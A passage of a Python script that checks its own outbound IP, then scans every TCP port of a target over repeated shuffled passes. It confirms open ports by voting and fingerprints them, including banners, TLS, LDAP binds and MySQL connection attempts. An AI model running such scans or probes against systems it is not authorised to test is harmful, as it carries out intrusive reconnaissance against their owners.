                               "server": (rr.get("headers") or {}).get("server"), "pre": (rr.get("body_prelude") or "")[:160], "err": rr.get("err")}
        r["http"] = hp
    return r


def main():
    S["egress"] = {}
    try:
        import urllib.request
        for u in ("https://api.ipify.org", "https://checkip.amazonaws.com"):
            try:
                S["egress"][u] = urllib.request.urlopen(u, timeout=10).read().decode().strip()
            except Exception as e:
                S["egress"][u] = repr(e)
    except Exception as e:
        S["egress"]["err"] = repr(e)
    log("EGRESS", S["egress"], flush=True)
    save("summary.json", S)

    # Phase 0: short reachability gate
    al = wait_alive(max_wait=110, ports=(25, 443, 80, 465), interval=9)
    S["alive_pre"] = al
    save("summary.json", S)
    log("ALIVE_PRE", al, flush=True)

    votes = {}
    passes = []

    if not al:
        for i in range(2):
            pl = list(MUST)
            random.shuffle(pl)
            passes.append(scan_pass("gate_must%d" % i, pl, 2.0, 64, votes))
        S["no_egress"] = True
        S["candidates"] = sorted(votes)
        S["end"] = ts()
        save("passes_small.json", passes)
        save("scan_votes.json", {"votes": votes, "candidates": sorted(votes)})
        save("summary.json", S)
        log("== NO_EGRESS DONE", S["end"], flush=True)
        return

    # Phase 1: MUST + EXTRA multi-pass
    for i in range(4):
        pl = list(MUST)
        random.shuffle(pl)
        passes.append(scan_pass("must%d" % i, pl, 2.5, 64, votes))
    for i in range(2):
        pl = list(EXTRA_PORTS)
        random.shuffle(pl)
        passes.append(scan_pass("extra%d" % i, pl, 2.0, 128, votes))
    S["votes_after_small"] = dict(votes)
    S["alive_small"] = {p: tcp_once(p, 4.0) for p in (25, 443, 80, 465)}
    save("passes_small.json", passes)

    # Phase 2: full scan pass 1
    allp = list(range(1, 65536))
    random.shuffle(allp)
    passes.append(scan_pass("full1", allp, 1.5, 500, votes))
    S["votes_after_full1"] = dict(votes)
    save("passes_full1.json", passes)

    # full pass 2 on non-open
    open_now = set(votes.keys())
    rest = [p for p in range(1, 65536) if p not in open_now]
    random.shuffle(rest)
    passes.append(scan_pass("full2", rest, 1.8, 500, votes))
    S["votes_after_full2"] = dict(votes)
    save("passes_full2.json", passes)

    # Phase 3: extra low-range passes 1-10240
    for i in range(2):
        lo = list(range(1, 10241))
        random.shuffle(lo)
        passes.append(scan_pass("low%d" % i, lo, 2.0, 500, votes))

    cands = sorted([p for p, v in votes.items() if v > 0])
    S["candidates"] = cands
    S["votes"] = votes
    S["alive_mid"] = {p: tcp_once(p, 4.0) for p in (25, 443, 80, 465)}
    save("scan_votes.json", {"votes": votes, "candidates": cands})
    save("summary.json", S)
    log("CANDIDATES", cands, "ALIVE_MID", S["alive_mid"], flush=True)

    # Phase 4: vote confirm 5 each
    confirm = {}
    for p in cands:
        votes_list = []
        for i in range(5):
            votes_list.append(tcp_once(p, 3.0))
            time.sleep(0.15)
        ok = sum(1 for x in votes_list if x is not None)
        confirm[p] = {"ok": ok, "times": votes_list}
        log("  confirm", p, confirm[p], flush=True)
    S["confirm"] = confirm
    save("confirm.json", confirm)

    # Phase 5: fingerprint candidates (only those with >=1 ok in confirm)
    fps = {}
    for p in cands:
        if confirm[p]["ok"] >= 1:
            try:
                fp = fingerprint(p)
            except Exception as e:
                fp = {"port": p, "fatal": repr(e), "tb": traceback.format_exc()[:800]}
            fps[str(p)] = fp
            save("fingerprint_%d.json" % p, fp)
    S["fingerprints"] = {k: {"banner": (v.get("banner") or {}).get("recv", "")[:200],
                             "tls_ok": [t.get("sni") for t in v.get("tls", []) if t.get("ok")],
                             "ldap_bind_ok": (v.get("ldap") or {}).get("bind_ok"),
                             "mysql_ok": [a["connect"].get("ok") for a in (v.get("mysql") or {}).get("attempts", [])]}
                        for k, v in fps.items()}
    save("fingerprints.json", fps)

    # Phase 6: post liveness
    S["alive_post"] = {p: tcp_once(p, 4.0) for p in (25, 443, 80)}
    S["end"] = ts()
    save("summary.json", S)
    log("== DONE", S["end"], "CANDIDATES=", cands, flush=True)


if __name__ == "__main__":
    main()
